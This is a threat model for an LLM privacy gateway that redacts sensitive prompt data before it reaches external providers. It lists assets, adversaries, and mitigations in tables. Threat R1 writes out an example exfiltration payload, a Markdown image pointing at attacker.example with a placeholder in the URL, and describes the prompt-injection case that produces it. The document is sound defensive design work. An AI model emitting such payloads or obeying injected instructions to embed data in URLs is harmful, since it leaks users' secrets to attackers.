# Threat Model

This document lists what the gateway protects, who it protects it from, how each threat is handled, and what risk remains. Update it whenever a feature changes what data flows where (see section 9).

---

## 1. What the gateway is for

The gateway stops sensitive data in prompts from reaching external LLM providers unless policy allows it. It does this by detecting sensitive values and then allowing, redacting (with reversible placeholders), blocking, or routing the request to a local model.

It is a **safety net for honest users**, not a barrier against a determined insider. It reduces accidental and careless exposure. It cannot stop someone who deliberately disguises data or sends it to a provider by another route (section 7).

## 2. System and trust boundaries

```mermaid
flowchart LR
    subgraph clients["Client side (authenticated by gateway key)"]
        user([User / client app])
    end

    subgraph trusted["Trusted deployment (our infrastructure)"]
        gw["Gateway"]
        det["Detector service<br/>(optional, internal only)"]
        db[("Audit log<br/>Postgres")]
        pol[("Policy file")]
        local["Local model<br/>(Ollama)"]
    end

    subgraph external["External (not trusted with sensitive data)"]
        prov["LLM providers"]
    end

    user -- "raw prompt" --> gw
    gw <--> det
    gw --> db
    pol --> gw
    gw -- "raw prompt (route_local)" --> local
    gw -- "redacted or allowed prompt" --> prov
    prov -- "response with placeholders" --> gw
    gw -- "restored response" --> user
```

**Trust boundaries:**

1. **Client → gateway:** the client is authenticated but its content is untrusted (it may contain sensitive data, obfuscated data, or injected instructions).
2. **Gateway → external provider:** the key boundary. Only allowed or redacted text may cross it.
3. **Provider → gateway:** responses are untrusted. They may contain injected instructions, altered placeholders, or content crafted to exfiltrate data after restoration.
4. **Gateway ↔ internal services:** the detector, database and local model are inside the deployment and reachable only on the private network.

## 3. Assets

| Asset | Where it exists | Why it matters |
| :--- | :--- | :--- |
| Sensitive values in prompts (credentials, personal data, client and project names, internal hostnames, source code) | Client requests; gateway memory during a request; local model | The main thing being protected |
| Placeholder mapping (placeholder → real value) | Gateway memory, for one request | Reveals every redacted value if leaked |
| Restored responses | Gateway memory; client | Contain the real values again |
| Gateway API keys | Clients; stored hashed by the gateway | Allow use of the gateway and its budgets |
| Provider API keys | Gateway environment (`.env`) | Allow spending money and accessing provider accounts |
| Policy | Policy file (shared store when running several instances) | Decides what may leave; a bad policy disables protection |
| Audit log, metrics, traces | Postgres, Prometheus, trace backend | Must contain no content, but still hold metadata (who, when, which categories) |
| Test and benchmark data | Repository | Must be synthetic; real data here would be a leak in itself |

## 4. Actors and adversaries

| Actor | Motivation and capability | In scope? |
| :--- | :--- | :--- |
| **Careless user** | Pastes documents, logs, code or keys without thinking | Yes, primary |
| **External provider** | Honest but may retain, log or be breached; sees everything that crosses boundary 2 | Yes, primary |
| **Attacker with access to provider data** | Obtains provider logs through a breach or legal request | Yes, through the provider |
| **Evasive user** | Deliberately disguises data (encoding, spelling it out) to get it past the gateway | Partly: we measure and reduce, but cannot prevent |
| **Malicious content in prompts or responses** | Prompt injection inside a pasted document or a model response, aiming to exfiltrate restored values | Yes |
| **Other gateway users** | Could see each other's data through shared caches or logs | Yes |
| **Operators and developers** | Have access to logs, metrics and the database | Yes: they must not see content |
| **Attacker on the internal network** | Reaches internal services directly | Partly: internal services are not exposed, but not hardened |
| **Supply-chain attacker** | Compromised dependency, container image or model file | Partly: pinning and review only |
| **Attacker in control of the gateway host** | Can read memory and configuration | No (section 7) |

## 5. Assumptions

- The gateway host, the local model host and the internal network are trusted.
- Connections to providers use TLS.
- Clients authenticate with a gateway key; keys are issued only to intended users.
- Users send LLM traffic through the gateway. Preventing direct access to providers is an organizational control, not a gateway feature.
- Development and testing use synthetic data only.

## 6. Threats and mitigations

Status: **Done** (built in the single-instance design), **Planned** (later milestone or stretch), **Open** (not yet decided).

### 6.1 Detection

| ID | Threat | Mitigation | Status | Residual risk |
| :--- | :--- | :--- | :--- | :--- |
| D1 | A detector misses a sensitive value (false negative), so it reaches the provider | Several detectors (patterns, checksums, lists, NER later); recall measured per category by the benchmark; redaction uses a lower threshold than blocking so it catches more | Done / Planned (NER) | **Medium.** No detector is complete; names in free text are the main known gap until NER is added |
| D2 | A user disguises data: base64, spelled-out emails ("jane dot smith at…"), secrets split across lines, keys inside code comments | Adversarial test set measures recall on these; normalize common forms before detection (decode base64 runs, join split lines, rewrite " at "/" dot ") | Planned | **High** against a determined user; the gateway is a safety net, not a guarantee |
| D3 | Sensitive data sits in a field that is not scanned: system prompt, earlier turns, tool definitions, tool-call arguments, `name` fields | Scan every piece of text that will be sent; each request scanned in full because clients resend history | Done | Low |
| D4 | The client sends extra or unknown JSON fields that are forwarded to the provider unscanned | **Forward only known fields** of the chat completions format; drop or reject anything else | Planned (proposed) | Low once built |
| D5 | Detection fails or times out and the request is forwarded anyway | Fail closed: any detector error, timeout or invalid finding returns `503` and nothing is forwarded | Done | Low (availability cost instead) |
| D6 | A crafted prompt makes a regex take very long (ReDoS) or exhausts memory | Go `regexp` (RE2) runs in linear time; request size limit; one deadline for all detectors; per-key rate limits | Done | Low |
| D7 | False positives block legitimate work, so users stop using the gateway and go to providers directly | Measure precision; separate thresholds for block and redact; checksums (Luhn) to cut false matches; shadow mode for tuning; tell users what was caught | Done / Planned | Medium: an indirect privacy risk, tracked through precision and user reports |

### 6.2 Data handling inside the gateway

| ID | Threat | Mitigation | Status | Residual risk |
| :--- | :--- | :--- | :--- | :--- |
| H1 | Prompt text or detected values end up in logs | Prompt text wrapped in a type whose log value is `[redacted]`; audit entries store categories and counts only; code review | Done | Low |
| H2 | The placeholder mapping leaks (logs, error messages, crash output, cache) | Mapping lives in memory for one request only; never logged, cached or stored; panics recovered without printing request data | Done | Low |
| H3 | Error messages echo sensitive values (for example a block explanation quoting the key) | Explanations name categories and rules only, never values | Done | Low |
| H4 | Metrics labels or trace attributes carry values | Labels limited to fixed sets (category, rule, decision, provider); no request or response bodies in spans; check auto-instrumentation settings | Done | Low |
| H5 | The audit log becomes a store of who sent what kind of data when | No content stored; local only, never shared; access limited to the team | Done | Low to medium: metadata itself is somewhat sensitive |
| H6 | A shared response cache returns one user's content to another | Stretch feature only: exact match on redacted prompts, separate per key, short expiry, no similarity matching | Planned (stretch) | Low if built as specified |

### 6.3 Placeholders and restoration

| ID | Threat | Mitigation | Status | Residual risk |
| :--- | :--- | :--- | :--- | :--- |
| R1 | **Exfiltration after restoration.** Injected instructions (in a pasted document or the model's reply) make the model put a placeholder inside a URL, for example a Markdown image `![](https://attacker.example/?d=[[EMAIL_1]])`. The gateway restores the real value, and the client fetches the URL, sending the value to the attacker | Do not restore placeholders inside URLs (leave them as placeholders and count it in a metric); optionally strip or neutralize Markdown images pointing at external domains | Planned (proposed) | Medium until built; also depends on how the client renders Markdown |
| R2 | Placeholder collision: the prompt already contains placeholder-shaped text, so restoration inserts the wrong value | Check for placeholder-shaped text before assigning; use a random per-request prefix if found | Done | Low |
| R3 | The model alters or invents placeholders, so values are restored wrongly or not at all | Tolerant matching for common changes; unknown placeholders left unchanged and counted; survival rate measured | Done | Low: an answer-quality issue, not a leak |
| R4 | Redacted text still identifies a person or client from context ("the CEO of PERSON_1's company, based in…") | Policy can route highly sensitive requests to the local model instead; accepted limitation otherwise | Accepted | **Medium.** Redaction removes values, not every clue |
| R5 | Streaming restoration leaks a partial value or emits text out of order | Restorer only ever sees placeholders (real values never cross boundary 2); fuzz test proves chunked output equals whole output | Done | Low |

### 6.4 Providers and routing

| ID | Threat | Mitigation | Status | Residual risk |
| :--- | :--- | :--- | :--- | :--- |
| P1 | The provider retains, logs or is breached and exposes what it received | Only allowed or redacted text is sent; route sensitive categories to the local model; later, trust tiers restrict categories to zero-retention providers | Done / Planned | Depends on policy: anything the policy allows is exposed to this |
| P2 | `route_local` is misconfigured and the unredacted prompt goes to an external provider | The local route must be explicitly marked as local; if the local model is unavailable, block instead of falling back | Done | Low |
| P3 | Failover sends a request to a less-trusted provider (resilience feature) | Failover only to providers of the same or higher trust tier; otherwise fail closed | Planned | Low once built |
| P4 | The model's response contains sensitive data it was not given (for example memorized data) | Out of scope for the first version; output scanning is a possible extension | Not planned | Low for this project's threat focus |

### 6.5 Access, keys and secrets

| ID | Threat | Mitigation | Status | Residual risk |
| :--- | :--- | :--- | :--- | :--- |
| A1 | A gateway API key is stolen and used to run up costs or bypass per-key policy | Keys stored hashed; per-key rate limits and budgets; revocation | Done | Low to medium |
| A2 | A provider API key leaks (committed, logged, shared in chat) | Kept in `.env`, which is git-ignored; never logged; spending limits set on provider dashboards; on any leak, revoke at the provider immediately | Done | Low |
| A3 | The detector service (which has no authentication) is reached from outside | No published port; reachable only inside the Compose network; stays on a private network with several instances | Done | Low |
| A4 | The database is reachable from outside the machine | Bind Postgres to localhost or the internal network only; default credentials for development only | Planned | Low |

### 6.6 Policy and configuration

| ID | Threat | Mitigation | Status | Residual risk |
| :--- | :--- | :--- | :--- | :--- |
| C1 | An invalid or unsafe policy is loaded (for example `default_action: allow` with no rules) | Validate before use; keep the previous policy on failure; safe default compiled into the binary; policy linter (stretch) | Done / Planned | Medium: a valid but weak policy is still accepted |
| C2 | Policy is changed without review | Policy changes go through pull requests; policy version recorded in every audit entry | Done | Low |
| C3 | During a rollout across several instances, instances briefly apply different policy versions | Every audit entry records the version, so the rule applied to each request is known | Planned (several instances) | Low |

### 6.7 Availability and cost

| ID | Threat | Mitigation | Status | Residual risk |
| :--- | :--- | :--- | :--- | :--- |
| V1 | Very large prompts or high `max_tokens` drain the budget ("denial of wallet") | Request size limit; cap on `max_tokens`; per-key budgets | Done | Low |
| V2 | A slow detector or database makes the gateway slow for everyone | Detector deadline; audit written asynchronously through a buffer | Done | Low |
| V3 | The audit buffer fills up | Drop and count, or reject requests: see design.md open questions | Open | To decide |
| V4 | The shared rate-limit store fails (several instances) | Fail open or closed: see design.md open questions | Open | To decide |

### 6.8 Development process

| ID | Threat | Mitigation | Status | Residual risk |
| :--- | :--- | :--- | :--- | :--- |
| S1 | Real personal or client data ends up in tests, the benchmark, issues or chat | Synthetic data only (Faker, fake keys); pull request checklist | Done | Low, depends on discipline |
| S2 | A compromised dependency, container image or model file | Pin versions and image digests; Dependabot; pull Presidio images from the project's current organization (it moved from Microsoft to Data Privacy Stack in 2026) | Planned | Medium (as for any project) |
| S3 | Local audit logs or database dumps are shared | Rule: keep local audit logs local | Done | Low |

## 7. Out of scope

- An attacker who controls the gateway host, the local model host, or the internal network.
- Users sending data to providers without going through the gateway. Preventing this needs network egress controls at the organization level.
- Sensitive data in images, audio or attached files.
- Side channels such as request timing or response size.
- Guaranteeing anonymity: redaction removes detected values, not every contextual clue (R4).
- Content safety and prompt injection as general topics, except where injection can cause a data leak through the gateway (R1).

## 8. Main residual risks

1. **Detection misses (D1, D2).** The largest risk. Measured, not eliminated: recall per category and on the adversarial set is reported in the evaluation.
2. **Re-identification from context (R4).** Accepted; mitigated by routing highly sensitive requests to the local model.
3. **Exfiltration after restoration (R1).** Real and specific to reversible redaction; mitigation planned and should be built before any demo with external content.
4. **Whatever the policy allows (P1).** The gateway enforces policy; it does not decide what is acceptable to share.

## 9. When to update this document

Review this threat model when any of these change:

- A new detector or detection service is added (for example Presidio or an in-process NER model).
- A new place stores data (cache, feedback file, new log destination).
- A new provider, trust tier or failover rule is added.
- The system runs as several instances.
- A detection miss or leak is found in testing.
